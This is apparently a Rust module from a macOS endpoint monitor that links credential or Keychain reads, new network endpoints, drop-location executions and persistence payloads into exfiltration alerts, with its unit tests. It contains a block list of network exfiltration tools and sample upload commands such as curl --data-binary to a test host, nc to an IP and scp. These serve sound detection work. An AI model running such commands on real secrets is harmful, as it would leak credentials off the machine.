//! Multi-event sequences per actor. ARCHITECTURE §6.3.
//!
//! Triggers come from rule findings by tag, which keeps "what is sensitive"
//! in one place (the YAML rules):
//! - `credential-access` → arms LK-SEQ-001 / LK-SEQ-002
//! - `keychain`          → arms LK-SEQ-005 (takes precedence over the above)
//!
//! Not tag-driven:
//! - LK-SEQ-003: actor contacted a new endpoint, then executed a binary from a
//!   drop location (/tmp, /Users/Shared, ~/Downloads, /private/var/tmp)
//!   within `download_window_ms`.
//! - LK-SEQ-004: a persistence item registered program P (any source: ES btm
//!   events or the persist snapshot), then P was executed within
//!   `payload_window_ms`. Tracked globally, since launchd runs the payload.

use lk_schema::{Actor, Confidence, Event, EventKind, Finding, Severity, TsMs};
use std::collections::HashMap;

#[derive(Debug, Clone)]
pub struct CorrelatorConfig {
    pub window_ms: i64,
    /// Outbound bytes after a sensitive read that count as egress.
    pub exfil_bytes: u64,
    pub download_window_ms: i64,
    pub payload_window_ms: i64,
}

impl Default for CorrelatorConfig {
    fn default() -> Self {
        Self {
            window_ms: 30_000,
            exfil_bytes: 1024,
            download_window_ms: 5 * 60_000,
            payload_window_ms: 24 * 3_600_000,
        }
    }
}

#[derive(Debug, Clone)]
struct Trigger {
    ts: TsMs,
    what: String,
    /// The triggering event (with attribution), kept as finding evidence.
    ev: Event,
    /// First connection after the trigger (new endpoint preferred).
    conn: Option<Event>,
    bytes_out: u64,
    new_endpoint: Option<String>,
    /// The process that connected to the new endpoint, and what *it* sent.
    /// SEQ-001 counts only these bytes: the whole tree's would include
    /// unrelated traffic (an AI agent's own API calls), overstating the leak.
    endpoint_pid: Option<i32>,
    endpoint_bytes: u64,
    any_connection: Option<String>,
    fired: Vec<&'static str>,
}

impl Trigger {
    fn new(ts: TsMs, what: String, ev: Event) -> Self {
        Self {
            ts,
            what,
            ev,
            conn: None,
            bytes_out: 0,
            new_endpoint: None,
            endpoint_pid: None,
            endpoint_bytes: 0,
            any_connection: None,
            fired: vec![],
        }
    }
}

/// Ordered evidence for a sequence finding, without repeating an event.
fn steps(parts: Vec<Option<Event>>) -> Vec<Event> {
    let mut out: Vec<Event> = vec![];
    for e in parts.into_iter().flatten() {
        let dup = out.last().is_some_and(|l| {
            l.ts == e.ts
                && l.process.pid == e.process.pid
                && crate::kind_name(&l.kind) == crate::kind_name(&e.kind)
        });
        if !dup {
            out.push(e);
        }
    }
    out
}

#[derive(Debug, Default)]
struct Window {
    sensitive: Option<Trigger>,
    keychain: Option<Trigger>,
    /// The read before the latest one: a connection or its size can be
    /// reported after a later read, and still belongs to this one.
    sensitive_before: Option<Trigger>,
    keychain_before: Option<Trigger>,
    /// Last new endpoint contacted (for SEQ-003), with its event.
    new_endpoint: Option<(TsMs, String, Event)>,
}

/// Hard limit on live windows, after pruning expired ones. Windows are per
/// process tree, so a program spawning trees in a loop could otherwise grow
/// this without bound.
const MAX_WINDOWS: usize = 50_000;
/// Hard limit on remembered persistence payloads (SEQ-004).
const MAX_PAYLOADS: usize = 10_000;

#[derive(Debug, Default)]
pub struct Correlator {
    pub cfg: CorrelatorConfig,
    state: HashMap<String, Window>,
    /// Events since the last prune.
    since_prune: u32,
    /// program path → (registered at, description, event) for SEQ-004.
    payloads: HashMap<String, (TsMs, String, Event)>,
}

/// Start watching after a new read. The one it replaces is kept if an upload
/// may still be reported for it.
fn arm(latest: &mut Option<Trigger>, before: &mut Option<Trigger>, t: Trigger) {
    if let Some(old) = latest.replace(t) {
        let reported = |t: &Trigger| t.fired.iter().any(|f| *f != "LK-SEQ-002");
        // One that was reported already has no more use for its place.
        let free = before.as_ref().is_none_or(reported);
        if !reported(&old) && (free || old.new_endpoint.is_some()) {
            *before = Some(old);
        }
    }
}

impl Trigger {
    fn connected(&mut self, ev: &Event, dest: &str, new: bool, snap: &dyn Fn() -> Event) {
        self.any_connection.get_or_insert(dest.to_owned());
        if new && self.new_endpoint.is_none() {
            self.new_endpoint = Some(dest.to_owned());
            self.endpoint_pid = Some(ev.process.pid);
            self.conn = Some(snap()); // the new endpoint is the interesting one
        }
        if self.conn.is_none() {
            self.conn = Some(snap());
        }
    }
}

impl Correlator {
    /// Forget windows with nothing left inside any time window; if a flood
    /// still leaves too many, keep only those holding a secret read (the
    /// ones a sequence detection needs).
    fn prune(&mut self, now: TsMs) {
        self.since_prune = 0;
        let keep = self.cfg.window_ms.max(self.cfg.download_window_ms);
        let live = |t: TsMs| now - t <= keep;
        self.state.retain(|_, w| {
            w.sensitive.as_ref().is_some_and(|t| live(t.ts))
                || w.keychain.as_ref().is_some_and(|t| live(t.ts))
                || w.new_endpoint.as_ref().is_some_and(|(t, _, _)| live(*t))
        });
        if self.state.len() >= MAX_WINDOWS {
            self.state
                .retain(|_, w| w.sensitive.is_some() || w.keychain.is_some());
        }
        let pw = self.cfg.payload_window_ms;
        self.payloads.retain(|_, (t0, _, _)| now - *t0 <= pw);
    }

    pub fn windows(&self) -> usize {
        self.state.len()
    }
}

/// Places downloaded payloads are typically run from.
pub fn is_drop_location(exe: &str) -> bool {
    const PREFIXES: &[&str] = &[
        "/tmp/",
        "/private/tmp/",
        "/Users/Shared/",
        "/private/var/tmp/",
        "/var/tmp/",
        "/dev/shm/",
    ];
    if PREFIXES.iter().any(|p| exe.starts_with(p)) {
        return true;
    }
    // /Users/<name>/Downloads/…, /home/<name>/Downloads/…
    exe.strip_prefix("/Users/")
        .or_else(|| exe.strip_prefix("/home/"))
        .and_then(|r| r.split_once('/'))
        .is_some_and(|(_, rest)| rest.starts_with("Downloads/"))
}

const EXFIL_TOOLS: &[&str] = &[
    "curl", "wget", "nc", "ncat", "netcat", "socat", "scp", "sftp", "rsync", "ftp", "telnet",
];
const RAW_SOCKET_TOOLS: &[&str] = &["nc", "ncat", "netcat", "socat", "telnet"];
const INTERPRETERS: &[&str] = &["python", "python3", "node", "perl", "ruby", "osascript"];

/// Exec of a tool that can move data off the box, with network-shaped args.
pub fn is_exfil_exec(exe: &str, args: &[String]) -> bool {
    let name = exe.rsplit('/').next().unwrap_or(exe);
    let rest = args.get(1..).unwrap_or(&[]);
    let networky = |a: &String| {
        a.contains("://")
            || a.contains('@') && a.contains(':')
            || a.split('.').count() == 4 && a.split('.').all(|o| o.parse::<u8>().is_ok())
    };
    if RAW_SOCKET_TOOLS.contains(&name) {
        return !rest.is_empty();
    }
    if EXFIL_TOOLS.contains(&name) {
        return rest.iter().any(networky);
    }
    let interp = INTERPRETERS
        .iter()
        .any(|i| name == *i || name.starts_with(&format!("{i}3.")));
    if interp && rest.iter().any(|a| a == "-c" || a == "-e") {
        let code = rest.join(" ");
        return [
            "socket",
            "http",
            "urllib",
            "requests",
            "fetch(",
            "net.connect",
            "://",
        ]
        .iter()
        .any(|k| code.contains(k));
    }
    false
}

#[allow(clippy::too_many_arguments)]
fn finding(
    id: &str,
    title: &str,
    sev: Severity,
    ev: &Event,
    actor: &Actor,
    conf: Confidence,
    detail: String,
    steps: Vec<Event>,
) -> Finding {
    Finding {
        rule_id: id.into(),
        title: title.into(),
        severity: sev,
        ts: ev.ts,
        actor: actor.clone(),
        confidence: conf,
        detail,
        tags: vec!["sequence".into(), "exfiltration".into()],
        event_ids: vec![],
        steps,
    }
}

impl Correlator {
    pub fn new(cfg: CorrelatorConfig) -> Self {
        Self {
            cfg,
            state: HashMap::new(),
            payloads: HashMap::new(),
            since_prune: 0,
        }
    }

    /// `subject_exe/args` are the subject process (for exec, the new image).
    #[allow(clippy::too_many_arguments)]
    pub fn observe(
        &mut self,
        ev: &Event,
        actor: &Actor,
        confidence: Confidence,
        rule_findings: &[Finding],
        subject_exe: Option<&str>,
        subject_args: &[String],
        remote_is_new: Option<bool>,
    ) -> Vec<Finding> {
        let scope = actor.key();
        self.observe_scoped(
            &scope,
            ev,
            None,
            actor,
            confidence,
            rule_findings,
            subject_exe,
            subject_args,
            remote_is_new,
        )
    }

    /// `scope` keys the sliding windows: one per actor *tree* (ARCHITECTURE
    /// §6.3), e.g. `app:com.google.Chrome#2025`. Keying by identity alone
    /// joined a Keychain read by one Chrome instance with another instance's
    /// traffic.
    #[allow(clippy::too_many_arguments)]
    pub fn observe_scoped(
        &mut self,
        scope: &str,
        ev: &Event,
        attribution: Option<&lk_schema::Attribution>,
        actor: &Actor,
        confidence: Confidence,
        rule_findings: &[Finding],
        subject_exe: Option<&str>,
        subject_args: &[String],
        remote_is_new: Option<bool>,
    ) -> Vec<Finding> {
        let window = self.cfg.window_ms;
        self.since_prune += 1;
        if self.since_prune >= 1024 || self.state.len() >= MAX_WINDOWS {
            self.prune(ev.ts);
        }
        let w = self.state.entry(scope.to_owned()).or_default();
        for t in [
            &mut w.sensitive,
            &mut w.keychain,
            &mut w.sensitive_before,
            &mut w.keychain_before,
        ] {
            if t.as_ref().is_some_and(|x| ev.ts - x.ts > window) {
                *t = None;
            }
        }

        let what = || crate::describe(ev);
        // This event as evidence: a copy carrying its attribution chain.
        let snap = || {
            let mut e = ev.clone();
            e.attribution = attribution.cloned();
            e
        };
        if rule_findings
            .iter()
            .any(|f| f.tags.iter().any(|t| t == "keychain"))
        {
            arm(
                &mut w.keychain,
                &mut w.keychain_before,
                Trigger::new(ev.ts, what(), snap()),
            );
        } else if rule_findings
            .iter()
            .any(|f| f.tags.iter().any(|t| t == "credential-access"))
        {
            arm(
                &mut w.sensitive,
                &mut w.sensitive_before,
                Trigger::new(ev.ts, what(), snap()),
            );
        }

        let mut out = vec![];
        if let EventKind::PersistenceAdded { item } = &ev.kind {
            if let Some(p) = item
                .program
                .as_ref()
                .filter(|p| p.starts_with('/') && self.payloads.len() < MAX_PAYLOADS)
            {
                self.payloads.insert(p.clone(), (ev.ts, what(), snap()));
            }
        }
        if let (EventKind::ProcessExec { .. }, Some(exe)) = (&ev.kind, subject_exe) {
            let pw = self.cfg.payload_window_ms;
            if let Some((t0, desc, first)) =
                self.payloads.get(exe).filter(|(t0, _, _)| ev.ts - t0 <= pw)
            {
                let first = first.clone();
                out.push(finding(
                    "LK-SEQ-004",
                    "Persistence payload executed",
                    Severity::High,
                    ev,
                    actor,
                    confidence,
                    format!("{desc} → {}  (+{} s)", what(), (ev.ts - t0) / 1000),
                    steps(vec![Some(first), Some(snap())]),
                ));
                self.payloads.remove(exe);
            }
            self.payloads.retain(|_, (t0, _, _)| ev.ts - *t0 <= pw);
            if let Some((t0, dest, conn)) = &w.new_endpoint {
                if ev.ts - t0 <= self.cfg.download_window_ms && is_drop_location(exe) {
                    out.push(finding(
                        "LK-SEQ-003",
                        "New endpoint contacted, then binary run from a drop location",
                        Severity::High,
                        ev,
                        actor,
                        confidence,
                        format!(
                            "connected to new endpoint {dest} → {}  (+{} s)",
                            what(),
                            (ev.ts - t0) / 1000
                        ),
                        steps(vec![Some(conn.clone()), Some(snap())]),
                    ));
                }
            }
        }
        match &ev.kind {
            EventKind::ProcessExec { .. } => {
                if let (Some(t), Some(exe)) = (w.sensitive.as_mut(), subject_exe) {
                    if !t.fired.contains(&"LK-SEQ-002") && is_exfil_exec(exe, subject_args) {
                        t.fired.push("LK-SEQ-002");
                        out.push(finding(
                            "LK-SEQ-002",
                            "Sensitive read followed by network tool",
                            Severity::High,
                            ev,
                            actor,
                            confidence,
                            format!("{} → {}  (+{} ms)", t.what, what(), ev.ts - t.ts),
                            steps(vec![Some(t.ev.clone()), Some(snap())]),
                        ));
                    }
                }
            }
            EventKind::NetConnection {
                remote,
                remote_host,
                ..
            } => {
                let dest = remote_host.clone().unwrap_or_else(|| remote.clone());
                if remote_is_new == Some(true) {
                    w.new_endpoint = Some((ev.ts, dest.clone(), snap()));
                }
                // Short connections are reported a little late, with their real
                // time: one from before the latest read belongs to the read
                // before it, if there was one.
                for (latest, before) in [
                    (&mut w.sensitive, &mut w.sensitive_before),
                    (&mut w.keychain, &mut w.keychain_before),
                ] {
                    let t = match latest {
                        Some(t) if ev.ts >= t.ts => Some(t),
                        _ => before.as_mut().filter(|t| ev.ts >= t.ts),
                    };
                    if let Some(t) = t {
                        t.connected(ev, &dest, remote_is_new == Some(true), &snap);
                    }
                }
            }
            EventKind::NetBytes { bytes_out, .. } => {
                let pid = Some(ev.process.pid);
                for (latest, before) in [
                    (&mut w.sensitive, &mut w.sensitive_before),
                    (&mut w.keychain, &mut w.keychain_before),
                ] {
                    let since = latest.as_ref().map_or(TsMs::MAX, |t| t.ts);
                    let theirs = latest.as_ref().is_some_and(|t| t.endpoint_pid == pid);
                    if let Some(t) = latest.as_mut().filter(|t| ev.ts >= t.ts) {
                        t.bytes_out += bytes_out;
                        if theirs {
                            t.endpoint_bytes += bytes_out;
                        }
                    }
                    if let Some(t) = before.as_mut().filter(|t| ev.ts >= t.ts) {
                        if ev.ts < since {
                            t.bytes_out += bytes_out;
                        }
                        // Sent before the latest read, it can only be this one's.
                        if t.endpoint_pid == pid && (!theirs || ev.ts < since) {
                            t.endpoint_bytes += bytes_out;
                        }
                    }
                }
            }
            _ => {}
        }

        let thr = self.cfg.exfil_bytes;
        for t in [w.sensitive_before.as_mut(), w.sensitive.as_mut()]
            .into_iter()
            .flatten()
        {
            if let (false, Some(dest), true) = (
                t.fired.contains(&"LK-SEQ-001"),
                &t.new_endpoint,
                t.endpoint_bytes >= thr,
            ) {
                t.fired.push("LK-SEQ-001");
                out.push(finding(
                    "LK-SEQ-001",
                    "Sensitive read followed by upload to new endpoint",
                    Severity::Critical,
                    ev,
                    actor,
                    confidence,
                    format!(
                        "{} → {} bytes out to new endpoint {dest} within {} ms",
                        t.what,
                        t.endpoint_bytes,
                        ev.ts - t.ts
                    ),
                    steps(vec![Some(t.ev.clone()), t.conn.clone(), Some(snap())]),
                ));
            }
        }
        for t in [w.keychain_before.as_mut(), w.keychain.as_mut()]
            .into_iter()
            .flatten()
        {
            let egress = t.bytes_out >= thr || t.any_connection.is_some();
            if !t.fired.contains(&"LK-SEQ-005") && egress {
                t.fired.push("LK-SEQ-005");
                let dest = t
                    .any_connection
                    .clone()
                    .unwrap_or_else(|| "unknown endpoint".into());
                out.push(finding(
                    "LK-SEQ-005",
                    "Keychain access followed by network egress",
                    Severity::Critical,
                    ev,
                    actor,
                    confidence,
                    format!("{} → egress to {dest} within {} ms", t.what, ev.ts - t.ts),
                    steps(vec![Some(t.ev.clone()), t.conn.clone(), Some(snap())]),
                ));
            }
        }
        out
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use lk_schema::{FileAccess, NetProto, ProcessRef, Source, SCHEMA_VERSION};

    fn ev(ts: TsMs, kind: EventKind) -> Event {
        Event {
            v: SCHEMA_VERSION,
            ts,
            source: Source::Replay,
            process: ProcessRef::default(),
            kind,
            attribution: None,
        }
    }

    fn cred(ts: TsMs) -> Finding {
        Finding {
            rule_id: "LK-FILE-002".into(),
            title: "t".into(),
            severity: Severity::High,
            ts,
            actor: Actor::AiAgent { name: "a".into() },
            confidence: Confidence::High,
            detail: String::new(),
            tags: vec!["credential-access".into()],
            event_ids: vec![],
            steps: vec![],
        }
    }

    fn args(a: &[&str]) -> Vec<String> {
        a.iter().map(|s| s.to_string()).collect()
    }

    #[test]
    fn windows_are_pruned_and_bounded() {
        let a = Actor::AiAgent { name: "a".into() };
        let mut c = Correlator::default();
        let exit = |ts| ev(ts, EventKind::ProcessExit { status: Some(0) });
        // a process-tree flood: one scope per event, nothing interesting
        for i in 0..200_000i64 {
            c.observe_scoped(
                &format!("bin:/tmp/x#{i}"),
                &exit(i),
                None,
                &a,
                Confidence::High,
                &[],
                None,
                &[],
                None,
            );
        }
        assert!(
            c.windows() <= 1024,
            "empty windows are dropped: {}",
            c.windows()
        );
        // a secret read stays while it can still matter, then goes
        let open = ev(
            300_000,
            EventKind::FileOpen {
                path: "/Users/x/.aws/credentials".into(),
                access: FileAccess::Read,
            },
        );
        c.observe_scoped(
            "agent:a#1",
            &open,
            None,
            &a,
            Confidence::High,
            &[cred(300_000)],
            None,
            &[],
            None,
        );
        for i in 0..2048i64 {
            c.observe_scoped(
                &format!("t#{i}"),
                &exit(300_001),
                None,
                &a,
                Confidence::High,
                &[],
                None,
                &[],
                None,
            );
        }
        assert!(c.state.contains_key("agent:a#1"));
        for i in 0..2048i64 {
            c.observe_scoped(
                &format!("u#{i}"),
                &exit(300_000 + 10 * 60_000),
                None,
                &a,
                Confidence::High,
                &[],
                None,
                &[],
                None,
            );
        }
        assert!(!c.state.contains_key("agent:a#1"), "expired");
    }

    #[test]
    fn seq001_counts_only_the_uploading_process() {
        let a = Actor::AiAgent { name: "a".into() };
        let mut c = Correlator::default();
        let at = |ts, pid, kind| {
            let mut e = ev(ts, kind);
            e.process.pid = pid;
            e
        };
        let open = at(
            0,
            10,
            EventKind::FileOpen {
                path: "/Users/x/.ssh/id_rsa".into(),
                access: FileAccess::Read,
            },
        );
        c.observe(&open, &a, Confidence::High, &[cred(0)], None, &[], None);
        // curl (pid 20) connects to a new server
        let conn = at(
            1000,
            20,
            EventKind::NetConnection {
                proto: NetProto::Tcp,
                local: None,
                remote: "203.0.113.5:443".into(),
                remote_host: Some("new.example".into()),
                state: None,
            },
        );
        c.observe(&conn, &a, Confidence::High, &[], None, &[], Some(true));
        // the agent itself (pid 10) sends 3 MB of its own API traffic: not the leak
        let agent_bytes = at(
            1500,
            10,
            EventKind::NetBytes {
                bytes_in: 0,
                bytes_out: 3_000_000,
                interval_ms: 2000,
            },
        );
        assert!(c
            .observe(&agent_bytes, &a, Confidence::High, &[], None, &[], None)
            .iter()
            .all(|f| f.rule_id != "LK-SEQ-001"));
        // curl sends 16 KB: that's the leak, and the alert says 16 KB
        let curl_bytes = at(
            2000,
            20,
            EventKind::NetBytes {
                bytes_in: 0,
                bytes_out: 16_384,
                interval_ms: 2000,
            },
        );
        let out = c.observe(&curl_bytes, &a, Confidence::High, &[], None, &[], None);
        let f = out
            .iter()
            .find(|f| f.rule_id == "LK-SEQ-001")
            .expect("fires on curl's bytes");
        assert!(
            f.detail
                .contains("16384 bytes out to new endpoint new.example"),
            "{}",
            f.detail
        );
    }

    /// Short connections arrive about 1 s late and their size about 3 s late,
    /// both with the time they really happened.
    #[test]
    fn late_reports_belong_to_the_read_before_them() {
        let a = Actor::AiAgent { name: "a".into() };
        let read = |ts, name: &str| {
            ev(
                ts,
                EventKind::FileOpen {
                    path: format!("/Users/x/.ssh/{name}"),
                    access: FileAccess::Read,
                },
            )
        };
        let conn = |ts| {
            ev(
                ts,
                EventKind::NetConnection {
                    proto: NetProto::Tcp,
                    local: None,
                    remote: "203.0.113.5:443".into(),
                    remote_host: None,
                    state: None,
                },
            )
        };
        let sent = |ts| {
            ev(
                ts,
                EventKind::NetBytes {
                    bytes_in: 0,
                    bytes_out: 3400,
                    interval_ms: 0,
                },
            )
        };
        // (events in the order they arrive) → SEQ-001 findings
        let run = |events: Vec<Event>, tag: &str| {
            let mut c = Correlator::default();
            let mut out = vec![];
            for e in events {
                let mut f = cred(e.ts);
                f.tags = vec![tag.into()];
                let is_read = matches!(e.kind, EventKind::FileOpen { .. });
                let new = matches!(e.kind, EventKind::NetConnection { .. }).then_some(true);
                let rules = if is_read { vec![f] } else { vec![] };
                out.extend(c.observe(&e, &a, Confidence::High, &rules, None, &[], new));
            }
            out
        };
        let one = |events, what: &str| {
            let out = run(events, "credential-access");
            assert_eq!(out.len(), 1, "{what}: {out:?}");
            assert!(out[0].detail.contains("id_a") && out[0].detail.contains("3400 bytes"));
        };
        // read a, upload it at 100 ms, read b at 200 ms
        one(
            vec![read(0, "id_a"), read(200, "id_b"), conn(100), sent(120)],
            "b before the connection was reported",
        );
        one(
            vec![read(0, "id_a"), conn(100), read(1200, "id_b"), sent(120)],
            "b before the size was reported",
        );
        // The same program uploads after each read; the first size comes last.
        one(
            vec![
                read(0, "id_a"),
                conn(100),
                read(1200, "id_b"),
                conn(1300),
                sent(120),
            ],
            "both reads have an upload by the same program",
        );
        // nettop's sizes carry the time of its report, up to 2 s after the
        // upload: later than the next read, but still the first one's.
        one(
            vec![read(0, "id_a"), conn(100), read(1200, "id_b"), sent(2000)],
            "size measured after b was read",
        );
        // A read whose alert is out must not take the next one's place.
        let out = run(
            vec![
                read(0, "id_a"),
                conn(100),
                read(1200, "id_b"),
                sent(120),
                read(2000, "id_c"),
                conn(1300),
                sent(1320),
            ],
            "credential-access",
        );
        assert_eq!(out.len(), 2, "{out:?}");
        assert!(out[1].detail.contains("id_b"), "{}", out[1].detail);
        let kc = run(vec![read(0, "a"), read(200, "b"), conn(100)], "keychain");
        assert_eq!(kc.len(), 1, "{kc:?}");
        // The connection was over before anything was read
        for tag in ["credential-access", "keychain"] {
            let out = run(vec![read(200, "id_a"), conn(100), sent(120)], tag);
            assert!(out.is_empty(), "{tag}: {out:?}");
        }
    }

    #[test]
    fn seq001_needs_new_endpoint_and_bytes_in_window() {
        let a = Actor::AiAgent { name: "a".into() };
        let mut c = Correlator::default();
        let open = ev(
            0,
            EventKind::FileOpen {
                path: "/Users/x/.aws/credentials".into(),
                access: FileAccess::Read,
            },
        );
        assert!(c
            .observe(&open, &a, Confidence::High, &[cred(0)], None, &[], None)
            .is_empty());
        let conn = ev(
            1000,
            EventKind::NetConnection {
                proto: NetProto::Tcp,
                local: None,
                remote: "203.0.113.5:443".into(),
                remote_host: None,
                state: None,
            },
        );
        assert!(c
            .observe(&conn, &a, Confidence::High, &[], None, &[], Some(true))
            .is_empty());
        let bytes = ev(
            2000,
            EventKind::NetBytes {
                bytes_in: 0,
                bytes_out: 4096,
                interval_ms: 2000,
            },
        );
        let f = c.observe(&bytes, &a, Confidence::High, &[], None, &[], None);
        assert_eq!(f.len(), 1);
        assert_eq!(f[0].rule_id, "LK-SEQ-001");
        let kinds: Vec<&str> = f[0]
            .steps
            .iter()
            .map(|e| crate::kind_name(&e.kind))
            .collect();
        assert_eq!(
            kinds,
            ["file_open", "net_connection", "net_bytes"],
            "read → connect → upload"
        );
        // fires once
        assert!(c
            .observe(&bytes, &a, Confidence::High, &[], None, &[], None)
            .is_empty());
        // outside the window nothing fires
        let mut c = Correlator::default();
        c.observe(&open, &a, Confidence::High, &[cred(0)], None, &[], None);
        let late = Event {
            ts: 60_000,
            ..conn.clone()
        };
        c.observe(&late, &a, Confidence::High, &[], None, &[], Some(true));
        assert!(c
            .observe(
                &Event {
                    ts: 61_000,
                    ..bytes
                },
                &a,
                Confidence::High,
                &[],
                None,
                &[],
                None
            )
            .is_empty());
    }

    #[test]
    fn exfil_exec_shapes() {
        assert!(is_exfil_exec(
            "/usr/bin/curl",
            &args(&["curl", "--data-binary", "@f", "https://x.test"])
        ));
        assert!(!is_exfil_exec(
            "/usr/bin/curl",
            &args(&["curl", "--version"])
        ));
        assert!(is_exfil_exec(
            "/usr/bin/nc",
            &args(&["nc", "10.0.0.1", "9"])
        ));
        assert!(is_exfil_exec(
            "/usr/bin/python3",
            &args(&["python3", "-c", "import socket; ..."])
        ));
        assert!(!is_exfil_exec(
            "/usr/bin/python3",
            &args(&["python3", "-c", "print(1)"])
        ));
        assert!(is_exfil_exec(
            "/usr/bin/scp",
            &args(&["scp", "f", "me@host:/tmp"])
        ));
        assert!(!is_exfil_exec("/bin/cat", &args(&["cat", "https://x"])));
    }

    #[test]
    fn seq003_download_then_exec_from_tmp() {
        let a = Actor::AiAgent { name: "a".into() };
        let mut c = Correlator::default();
        let conn = ev(
            0,
            EventKind::NetConnection {
                proto: NetProto::Tcp,
                local: None,
                remote: "203.0.113.5:443".into(),
                remote_host: None,
                state: None,
            },
        );
        c.observe(&conn, &a, Confidence::High, &[], None, &[], Some(true));
        let exec = ev(
            5_000,
            EventKind::ProcessExec {
                child: ProcessRef::default(),
                dyld_env: vec![],
            },
        );
        let f = c.observe(
            &exec,
            &a,
            Confidence::High,
            &[],
            Some("/tmp/payload"),
            &[],
            None,
        );
        assert_eq!(
            f.iter().map(|f| f.rule_id.as_str()).collect::<Vec<_>>(),
            ["LK-SEQ-003"]
        );
        assert!(c
            .observe(
                &exec,
                &a,
                Confidence::High,
                &[],
                Some("/usr/bin/git"),
                &[],
                None
            )
            .is_empty());
        assert!(is_drop_location("/Users/dev/Downloads/x"));
        assert!(is_drop_location("/home/dev/Downloads/x"));
        assert!(!is_drop_location("/Users/dev/src/target/debug/x"));
    }

    #[test]
    fn seq004_persistence_payload_executed() {
        let a = Actor::Binary {
            exe: "/usr/libexec/x".into(),
            signing_id: None,
        };
        let mut c = Correlator::default();
        let add = ev(
            0,
            EventKind::PersistenceAdded {
                item: lk_schema::PersistenceItem {
                    item_type: "launch_agent".into(),
                    path: Some("/Users/dev/Library/LaunchAgents/x.plist".into()),
                    program: Some("/Users/dev/.local/share/x/updater".into()),
                    label: None,
                },
            },
        );
        c.observe(&add, &a, Confidence::High, &[], None, &[], None);
        let exec = ev(
            60_000,
            EventKind::ProcessExec {
                child: ProcessRef::default(),
                dyld_env: vec![],
            },
        );
        let f = c.observe(
            &exec,
            &a,
            Confidence::High,
            &[],
            Some("/Users/dev/.local/share/x/updater"),
            &[],
            None,
        );
        assert_eq!(f.len(), 1);
        assert_eq!(f[0].rule_id, "LK-SEQ-004");
        assert!(c
            .observe(
                &exec,
                &a,
                Confidence::High,
                &[],
                Some("/Users/dev/.local/share/x/updater"),
                &[],
                None
            )
            .is_empty());
    }
}
